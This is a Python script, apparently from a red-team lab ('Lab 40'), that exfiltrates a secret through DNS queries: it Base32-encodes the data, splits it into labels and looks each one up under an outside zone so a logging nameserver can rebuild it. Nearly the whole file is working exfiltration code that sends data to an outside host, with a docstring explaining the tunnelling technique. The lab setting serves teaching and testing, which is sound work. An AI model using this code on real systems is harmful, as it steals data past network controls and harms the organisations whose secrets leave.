"""Lab 40: the raw DNS tunnel, without the model. Send a secret out one query at a time.

A DNS query can carry data in the name itself: the attacker encodes the secret into the sub-labels of a
name under a zone they control, and every lookup delivers another piece. Here we Base32-encode the secret
(DNS labels are case-insensitive and allow only letters, digits and hyphen), split it into labels, and
look each one up through the cluster's own resolver. labdns writes down every name it is asked for;
`redteam.dnsdecode` reads that log and puts the secret back together.

Run inside a throw-away Pod in the cluster (it uses the cluster resolver). The image ships this file at
/app/dnsexfil.py, so `just dns-exfil "<secret>"` runs it there:
    python /app/dnsexfil.py "the secret to smuggle out"
"""
import base64
import socket
import sys

ZONE = "data.halcyon.test"
LABEL = 40  # characters of Base32 per label (DNS allows up to 63)


def chunks(text: str, size: int) -> list[str]:
    return [text[i:i + size] for i in range(0, len(text), size)]


def exfil(secret: str) -> None:
    encoded = base64.b32encode(secret.encode("utf-8")).decode("ascii").rstrip("=").lower()
    parts = chunks(encoded, LABEL)
    for seq, part in enumerate(parts):
        name = f"{seq}-{part}.{ZONE}"
        try:
            socket.getaddrinfo(name, None)  # the lookup is the send; labdns logs the name
        except OSError:
            pass  # NXDOMAIN or no address is fine: the query still reached the server
        print(f"sent {seq + 1}/{len(parts)}: {name}")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit('usage: python -m redteam.dnsexfil "<secret to smuggle>"')
    exfil(sys.argv[1])
